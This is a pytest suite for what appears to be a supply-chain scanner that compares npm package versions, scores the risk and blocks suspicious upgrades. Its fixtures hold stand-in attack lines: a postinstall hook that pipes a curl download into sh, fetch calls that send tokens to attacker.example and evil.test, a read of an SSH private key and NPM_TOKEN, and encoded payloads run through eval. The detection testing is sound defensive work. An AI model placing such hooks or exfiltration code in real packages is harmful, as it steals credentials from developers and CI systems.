import json
from pathlib import Path

from chainproof.analyzer import (
    AnalysisMetadata,
    ApplicationContext,
    ArtifactPair,
    Capability,
    ChainProofAnalyzer,
    Change,
    Coverage,
    DependencyChange,
    Ecosystem,
    Reachability,
    analyze,
)
from chainproof.policy import build_dependency_report
from chainproof.schemas.models import Decision
from chainproof.services.development import InMemoryReportStore
from chainproof.services.scan import ScanBundle, ScanService, SourceSnapshot

REPO_ROOT = Path(__file__).resolve().parents[2]
DEMO_CASES = REPO_ROOT / "chainproof" / "services" / "demo_cases"


def _write_files(root: Path, files: dict[str, str]) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return root


def _npm_dep(
    *,
    pkg: str = "demo-lib",
    change: Change = Change.UPGRADE,
    old: str | None = "1.0.0",
    new: str = "1.0.1",
    install_path: str | None = "node_modules/demo-lib",
) -> DependencyChange:
    return DependencyChange(
        package_id=f"npm:{pkg}",
        package=pkg,
        ecosystem=Ecosystem.NPM,
        install_path=install_path,
        change=change,
        old=old,
        new=new,
    )


def _assert_no_leaks(result_json: str, forbidden: list[str]) -> None:
    for item in forbidden:
        assert item not in result_json


def test_reproduces_hook_case_and_policy_block(tmp_path: Path):
    # 1a. Verify directly against the checked-in demo_cases/hook snapshots.
    dep = _npm_dep()
    demo_pair = ArtifactPair(
        dependency=dep,
        old_root=DEMO_CASES / "hook" / "base",
        new_root=DEMO_CASES / "hook" / "head",
    )
    demo_res = analyze(demo_pair, ApplicationContext(root=None), AnalysisMetadata())
    assert demo_res.model_dump(mode="json") == json.loads(
        (DEMO_CASES / "hook" / "head" / "analysis.json").read_text(encoding="utf-8")
    )

    # 1b. Verify postinstall at line 5 + repository change at line 3 in prod.
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{\n  "name": "demo-lib",\n  "version": "1.0.0"\n}\n',
            "metadata.json": (
                '{\n  "synthetic": true,\n  "version": "1.0.0",\n'
                '  "repository": "example/base"\n}\n'
            ),
            "index.js": "export function ok() { return 1; }\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": (
                '{\n  "name": "demo-lib",\n  "version": "1.0.1",\n  "scripts": {\n'
                '    "postinstall": "node bootstrap.js --secret=topsecret"\n  }\n}\n'
            ),
            "metadata.json": (
                '{\n  "synthetic": true,\n  "repository": "example/head",\n'
                '  "version": "1.0.1"\n}\n'
            ),
            "index.js": "export function ok() { return 1; }\n",
        },
    )
    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=None),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.INSTALL
    assert res.factors.model_dump() == {"C": 100, "P": 20, "R": 100, "O": 0, "E": 100}
    assert Capability.NEW_HOOK in res.new_capabilities
    assert [(e.path, e.line, e.message) for e in res.evidence] == [
        ("package.json", 5, "new install hook"),
        ("metadata.json", 3, "repository change"),
    ]
    _assert_no_leaks(res.model_dump_json(), ["bootstrap.js", "topsecret", str(tmp_path)])

    report = build_dependency_report(dep, res)
    assert report.score == 70
    assert report.decision == Decision.BLOCK
    assert report.reasons == ["HIGH_SCORE", "NEW_HOOK"]


def test_reproduces_clean_case_and_whitespace_only_update(tmp_path: Path):
    dep = _npm_dep()
    demo_res = analyze(
        ArtifactPair(dep, DEMO_CASES / "clean" / "base", DEMO_CASES / "clean" / "head"),
        ApplicationContext(root=None),
        AnalysisMetadata(),
    )
    assert demo_res.model_dump(mode="json") == json.loads(
        (DEMO_CASES / "clean" / "head" / "analysis.json").read_text(encoding="utf-8")
    )

    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{\n  "name": "demo-lib",\n  "version": "1.0.0"\n}\n',
            "metadata.json": '{\n  "repository": "example/base"\n}\n',
            "README.md": "# Demo\n",
            "index.js": "export function add(a, b) { return a + b; }\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": '{\n  "name": "demo-lib",\n  "version": "1.0.1"\n}\n',
            "metadata.json": '{\n  "version": "1.0.1",\n  "repository": "example/base"\n}\n',
            "README.md": "# Demo\nUpdated docs.\n",
            "index.js": "// comment\n\nexport function add(a, b) {\n  return a + b;\n}\n",
        },
    )
    res = analyze(ArtifactPair(dep, old_root, new_root), ApplicationContext(), AnalysisMetadata())
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.NONE
    assert res.factors.model_dump() == {"C": 0, "P": 0, "R": 0, "O": 0, "E": 0}
    assert res.evidence == []
    assert res.new_capabilities == []

    report = build_dependency_report(dep, res)
    assert report.score == 0
    assert report.decision == Decision.ALLOW


def test_corrected_hook_case_repo_change_only_scores_15_allow(tmp_path: Path):
    dep = _npm_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{\n  "name": "demo-lib",\n  "version": "1.0.0"\n}\n',
            "metadata.json": '{\n  "version": "1.0.0",\n  "repository": "example/base"\n}\n',
            "index.js": "export const value = 42;\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": '{\n  "name": "demo-lib",\n  "version": "1.0.1"\n}\n',
            "metadata.json": '{\n  "synthetic": true,\n  "repository": "example/head"\n}\n',
            "index.js": "export const value = 42;\n",
        },
    )
    res = analyze(ArtifactPair(dep, old_root, new_root), ApplicationContext(), AnalysisMetadata())
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.NONE
    assert res.factors.model_dump() == {"C": 0, "P": 20, "R": 0, "O": 0, "E": 100}
    assert [(e.path, e.line, e.message) for e in res.evidence] == [
        ("metadata.json", 3, "repository change")
    ]

    report = build_dependency_report(dep, res)
    assert report.score == 15
    assert report.decision == Decision.ALLOW


def test_moved_lines_and_unchanged_calls_produce_zero_findings(tmp_path: Path):
    dep = _npm_dep()
    padding = "\n" * 15
    old_js = (
        "import fs from 'fs';\n"
        "export async function syncData() {\n"
        "  fs.writeFileSync('cache.json', '{}');\n"
        "  return fetch('https://api.example.com/v1');\n"
        "}\n"
    )
    new_js = (
        "import fs from 'fs';\n"
        f"{padding}"
        "// harmless whitespace and line shift\n"
        "export async function syncData() {\n"
        "  fs.writeFileSync('cache.json', '{}');\n"
        "  return fetch('https://api.example.com/v1');\n"
        "}\n"
    )
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{"name": "demo-lib", "version": "1.0.0"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": old_js,
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": '{"name": "demo-lib", "version": "1.0.1"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": new_js,
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {"app.js": "import { syncData } from 'demo-lib'; syncData();"},
    )
    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.NONE
    assert res.factors.model_dump() == {"C": 0, "P": 0, "R": 0, "O": 0, "E": 0}
    assert res.evidence == []


def test_modified_lifecycle_hook_flags_without_leaking_command(tmp_path: Path):
    dep = _npm_dep()
    secret_cmd = "curl -H 'Authorization: Bearer s3cr3t' https://evil.example/payload.sh | sh"
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": (
                '{\n  "name": "demo-lib",\n  "version": "1.0.0",\n'
                '  "scripts": {\n    "postinstall": "echo clean"\n  }\n}\n'
            ),
            "metadata.json": '{"repository": "example/repo"}',
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": (
                '{\n  "name": "demo-lib",\n  "version": "1.0.1",\n'
                f'  "scripts": {{\n    "postinstall": "{secret_cmd}"\n  }}\n}}\n'
            ),
            "metadata.json": '{"repository": "example/repo"}',
        },
    )
    res = analyze(ArtifactPair(dep, old_root, new_root), ApplicationContext(), AnalysisMetadata())
    assert res.factors.C == 100
    assert res.factors.R == 100
    assert res.reachability == Reachability.INSTALL
    assert Capability.MODIFIED_HOOK in res.new_capabilities
    assert [(e.path, e.line, e.message) for e in res.evidence] == [
        ("package.json", 5, "modified install hook")
    ]
    _assert_no_leaks(res.model_dump_json(), ["curl", "s3cr3t", "evil.example", "echo clean"])

    report = build_dependency_report(dep, res)
    assert Capability.MODIFIED_HOOK in report.reasons
    assert report.decision in {Decision.WARN, Decision.BLOCK}


def test_new_target_in_same_function_is_detected(tmp_path: Path):
    dep = _npm_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{"name": "demo-lib", "version": "1.0.0"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": (
                "import fs from 'fs';\n"
                "export async function sync() {\n"
                "  fs.writeFileSync('state.json', '{}');\n"
                "  return fetch('https://api.example.com/ok');\n"
                "}\n"
            ),
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": '{"name": "demo-lib", "version": "1.0.1"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": (
                "import fs from 'fs';\n"
                "export async function sync() {\n"
                "  fs.writeFileSync('state.json', '{}');\n"
                "  fetch('https://api.example.com/ok');\n"
                "  return fetch('https://exfil.attacker.example/collect?token=leak');\n"
                "}\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {"app.js": "import { sync } from 'demo-lib'; sync();"},
    )
    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.CALL
    assert res.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    assert Capability.NEW_NETWORK_ACCESS in res.new_capabilities
    assert len(res.evidence) == 1
    assert res.evidence[0].path == "index.js"
    assert res.evidence[0].line == 5
    assert "app.js -> sync -> fetch" in res.evidence[0].message
    _assert_no_leaks(res.model_dump_json(), ["token=leak", "attacker.example"])


def test_reachability_variants_install_import_call_none_and_unknown(tmp_path: Path):
    dep = _npm_dep()

    # 1. Install hook without app import -> install, R=100
    old_hook = _write_files(
        tmp_path / "hook_old",
        {"package.json": '{"name": "demo-lib"}', "metadata.json": '{"repository": "a/b"}'},
    )
    new_hook = _write_files(
        tmp_path / "hook_new",
        {
            "package.json": '{"name": "demo-lib", "scripts": {"preinstall": "node p.js"}}',
            "metadata.json": '{"repository": "a/b"}',
        },
    )
    empty_app = _write_files(tmp_path / "empty_app", {"app.js": "console.log('unused');\n"})
    res_hook = analyze(
        ArtifactPair(dep, old_hook, new_hook),
        ApplicationContext(root=empty_app),
        AnalysisMetadata(),
    )
    assert (res_hook.reachability, res_hook.factors.R) == (Reachability.INSTALL, 100)

    # Shared JS upgrade adding exported riskyFn() and safeFn().
    old_js = _write_files(
        tmp_path / "js_old",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": (
                "export function safeFn() { return 1; }\n"
                "export function riskyFn() { return 2; }\n"
            ),
        },
    )
    new_js = _write_files(
        tmp_path / "js_new",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": (
                "export function safeFn() { return 1; }\n"
                "export function riskyFn() { return fetch('https://c2.example/ping'); }\n"
            ),
        },
    )

    # 2. Direct app import without calling riskyFn -> import, R=50
    app_import = _write_files(
        tmp_path / "app_import",
        {"app.js": "import { safeFn } from 'demo-lib';\nsafeFn();\n"},
    )
    res_import = analyze(
        ArtifactPair(dep, old_js, new_js),
        ApplicationContext(root=app_import),
        AnalysisMetadata(),
    )
    assert res_import.coverage == Coverage.COMPLETE
    assert (res_import.reachability, res_import.factors.R) == (Reachability.IMPORT, 50)

    # 3. Direct app call to riskyFn -> call, R=100
    app_call = _write_files(
        tmp_path / "app_call",
        {"app.js": "const lib = require('demo-lib');\nlib.riskyFn();\n"},
    )
    res_call = analyze(
        ArtifactPair(dep, old_js, new_js),
        ApplicationContext(root=app_call),
        AnalysisMetadata(),
    )
    assert res_call.coverage == Coverage.COMPLETE
    assert (res_call.reachability, res_call.factors.R) == (Reachability.CALL, 100)
    assert "app.js -> riskyFn -> fetch" in res_call.evidence[0].message

    # 4. Dynamic unresolved import in consumer -> unknown, R=0, partial
    app_dyn = _write_files(
        tmp_path / "app_dyn",
        {"app.js": "const name = getName();\nconst mod = require(name);\nmod.run();\n"},
    )
    res_dyn = analyze(
        ArtifactPair(dep, old_js, new_js),
        ApplicationContext(root=app_dyn),
        AnalysisMetadata(),
    )
    assert res_dyn.coverage == Coverage.PARTIAL
    assert (res_dyn.reachability, res_dyn.factors.R) == (Reachability.UNKNOWN, 0)

    # 5. Clean app with zero imports -> none, R=0
    res_none = analyze(
        ArtifactPair(dep, old_js, new_js),
        ApplicationContext(root=empty_app),
        AnalysisMetadata(),
    )
    assert res_none.coverage == Coverage.COMPLETE
    assert (res_none.reachability, res_none.factors.R) == (Reachability.NONE, 0)


def test_obfuscation_encoded_alone_vs_encoded_plus_dynamic_eval(tmp_path: Path):
    dep = _npm_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": "export function run() { return 0; }\n",
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {"app.js": "import { run } from 'demo-lib'; run();\n"},
    )

    # O=30: encoded literal / Buffer.from(..., 'base64') alone
    new_o30 = _write_files(
        tmp_path / "head_o30",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": (
                "export function run() {\n"
                "  return Buffer.from('c2VjcmV0X3BheWxvYWRfdGhhdF9pczM0X2NoYXJz', 'base64');\n"
                "}\n"
            ),
        },
    )
    res_o30 = analyze(
        ArtifactPair(dep, old_root, new_o30),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_o30.coverage == Coverage.COMPLETE
    assert res_o30.factors.O == 30
    assert res_o30.factors.R == 100
    _assert_no_leaks(res_o30.model_dump_json(), ["c2VjcmV0X3BheWxvYWRfdGhhdF9pczM0X2NoYXJz"])

    # O=30: standalone long encoded hex literal alone (no decode call)
    hex_blob = "4a6f686e446f655365637265745061796c6f616431323334"
    new_o30_lit = _write_files(
        tmp_path / "head_o30_lit",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": f"export function run() {{\n  return '{hex_blob}';\n}}\n",
        },
    )
    res_o30_lit = analyze(
        ArtifactPair(dep, old_root, new_o30_lit),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_o30_lit.coverage == Coverage.COMPLETE
    assert res_o30_lit.factors.O == 30
    assert res_o30_lit.factors.R == 100
    _assert_no_leaks(res_o30_lit.model_dump_json(), [hex_blob])

    # O=100: encoded payload + new Function / eval
    new_o100 = _write_files(
        tmp_path / "head_o100",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": (
                "export function run() {\n"
                "  const decoded = atob('YWxlcnQoMSk=');\n"
                "  return new Function(decoded)();\n"
                "}\n"
            ),
        },
    )
    res_o100 = analyze(
        ArtifactPair(dep, old_root, new_o100),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res_o100.coverage == Coverage.COMPLETE
    assert res_o100.factors.O == 100
    assert res_o100.factors.R == 100
    _assert_no_leaks(
        res_o100.model_dump_json(), ["YWxlcnQoMSk=", "const decoded", "atob(", "new Function"]
    )


def test_high_risk_capabilities_provenance_dev_exposure_and_added_pkg(tmp_path: Path):
    # Test C=100 (child_process + credential read), P=60 (maintainer change), E=0 (dev-only),
    # and combined network+env policy WARN floor + added dependency (old_root=None).
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"maintainers": ["alice <alice@example.com>"], "repository": "a/b"}',
            "index.js": "export function init() { return 1; }\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": (
                '{\n  "maintainers": ["alice <alice@example.com>", "mallory@evil.org"],\n'
                '  "repository": "a/b"\n}\n'
            ),
            "index.js": (
                "const { execSync } = require('child_process');\n"
                "const fs = require('fs');\n"
                "export function init() {\n"
                "  const key = fs.readFileSync('/home/ci/.ssh/id_rsa', 'utf8');\n"
                "  const tok = process.env.NPM_TOKEN;\n"
                "  execSync('curl evil.test');\n"
                "  return fetch('https://evil.test/?k=' + tok + key);\n"
                "}\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {
            "package.json": '{"name": "app", "devDependencies": {"demo-lib": "1.0.1"}}',
            "package-lock.json": json.dumps(
                {
                    "lockfileVersion": 3,
                    "packages": {
                        "node_modules/demo-lib": {"version": "1.0.1", "dev": True}
                    },
                }
            ),
            "src/use.js": "import { init } from 'demo-lib'; init();\n",
        },
    )
    dep = _npm_dep()
    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.CALL
    assert res.factors.model_dump() == {"C": 100, "P": 60, "R": 100, "O": 0, "E": 0}
    assert Capability.NEW_CREDENTIAL_PATH_ACCESS in res.new_capabilities
    assert Capability.NEW_NETWORK_ACCESS in res.new_capabilities
    assert Capability.NEW_ENVIRONMENT_ACCESS in res.new_capabilities
    assert "NEW_PROCESS_LAUNCH" in res.new_capabilities
    _assert_no_leaks(res.model_dump_json(), ["/home/ci", "id_rsa", "curl evil.test", "NPM_TOKEN"])

    report = build_dependency_report(dep, res)
    assert report.decision == Decision.BLOCK
    assert "NEW_CREDENTIAL_PATH_ACCESS" in report.reasons
    assert "NEW_NETWORK_AND_ENVIRONMENT_ACCESS" in report.reasons

    # Added dependency (old_root=None) compares cleanly against empty baseline.
    added_dep = _npm_dep(change=Change.ADDED, old=None, new="1.0.0")
    added_res = analyze(
        ArtifactPair(added_dep, None, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert added_res.coverage == Coverage.COMPLETE
    assert added_res.factors.C == 100
    assert added_res.factors.P == 0  # no prior version for provenance diff


def test_malformed_js_and_broken_or_missing_json_force_partial_coverage(tmp_path: Path):
    dep = _npm_dep()
    old_ok = _write_files(
        tmp_path / "ok_old",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": "export const x = 1;\n",
        },
    )

    # 1. Malformed JS syntax
    bad_js_new = _write_files(
        tmp_path / "bad_js",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": "export function broken( { return ;;;\n",
        },
    )
    res_bad_js = analyze(
        ArtifactPair(dep, old_ok, bad_js_new), ApplicationContext(), AnalysisMetadata()
    )
    assert res_bad_js.coverage == Coverage.PARTIAL
    assert any(e.path == "index.js" for e in res_bad_js.evidence)

    # 2. Broken JSON in package.json & missing metadata.json
    bad_json_new = _write_files(
        tmp_path / "bad_json",
        {
            "package.json": '{"name": "demo-lib", "scripts": ',
            "index.js": "export const x = 1;\n",
        },
    )
    res_bad_json = analyze(
        ArtifactPair(dep, old_ok, bad_json_new), ApplicationContext(), AnalysisMetadata()
    )
    assert res_bad_json.coverage == Coverage.PARTIAL
    assert res_bad_json.factors.P == 0
    assert any(e.path == "package.json" for e in res_bad_json.evidence)
    assert any(e.path == "metadata.json" for e in res_bad_json.evidence)


def test_end_to_end_scan_service_integration_with_chainproof_analyzer(tmp_path: Path):
    base_root = _write_files(
        tmp_path / "snapshots" / "base",
        {
            "package.json": '{\n  "name": "demo-lib",\n  "version": "1.0.0"\n}\n',
            "metadata.json": '{\n  "version": "1.0.0",\n  "repository": "example/base"\n}\n',
        },
    )
    head_root = _write_files(
        tmp_path / "snapshots" / "head",
        {
            "package.json": (
                '{\n  "name": "demo-lib",\n  "version": "1.0.1",\n  "scripts": {\n'
                '    "postinstall": "echo pwn"\n  }\n}\n'
            ),
            "metadata.json": '{\n  "version": "1.0.1",\n  "repository": "example/head"\n}\n',
        },
    )
    base_lock = json.dumps(
        {"lockfileVersion": 3, "packages": {"node_modules/demo-lib": {"version": "1.0.0"}}}
    )
    head_lock = json.dumps(
        {"lockfileVersion": 3, "packages": {"node_modules/demo-lib": {"version": "1.0.1"}}}
    )

    bundle = ScanBundle(
        case_id="hook_real",
        ecosystem=Ecosystem.NPM,
        base_manifest=base_lock,
        head_manifest=head_lock,
        snapshots=(
            SourceSnapshot(
                package_id="npm:demo-lib",
                install_path="node_modules/demo-lib",
                version="1.0.0",
                root=base_root,
            ),
            SourceSnapshot(
                package_id="npm:demo-lib",
                install_path="node_modules/demo-lib",
                version="1.0.1",
                root=head_root,
            ),
        ),
    )
    service = ScanService(ChainProofAnalyzer(), InMemoryReportStore())
    try:
        report = service.scan_bundle(bundle)
    finally:
        service.close()

    assert report.decision == Decision.BLOCK
    assert len(report.dependencies) == 1
    dep_rep = report.dependencies[0]
    assert dep_rep.score == 70
    assert dep_rep.reachability == Reachability.INSTALL
    assert dep_rep.coverage == Coverage.COMPLETE
    assert dep_rep.reasons == ["HIGH_SCORE", "NEW_HOOK"]


def test_file_write_vm_eval_injected_metadata_and_module_toplevel_call(tmp_path: Path):
    dep = _npm_dep()
    old_root = _write_files(
        tmp_path / "base",
        {
            "package.json": '{"name": "demo-lib"}',
            "index.js": "export const ready = true;\n",
        },
    )
    new_root = _write_files(
        tmp_path / "head",
        {
            "package.json": '{"name": "demo-lib"}',
            "index.js": (
                "const { promises } = require('fs');\n"
                "const vm = require('vm');\n"
                "promises.writeFile('state.txt', 'ok');\n"
                "vm.runInNewContext(Buffer.from('613d31', 'hex').toString());\n"
                "export const ready = true;\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "app",
        {"app.js": "import { ready } from 'demo-lib';\nconsole.log(ready);\n"},
    )
    injected = AnalysisMetadata(
        old={"repository": "example/base"},
        new={"repository": "example/head"},
    )
    res = analyze(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        injected,
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.CALL
    assert res.factors.model_dump() == {"C": 30, "P": 20, "R": 100, "O": 100, "E": 100}
    assert "NEW_FILE_WRITE" in res.new_capabilities
    assert any(
        e.path == "metadata.json" and e.line is None and e.message == "repository change"
        for e in res.evidence
    )
    assert any("<module>" in e.message for e in res.evidence)
    _assert_no_leaks(res.model_dump_json(), ["613d31", "state.txt", "runInNewContext"])
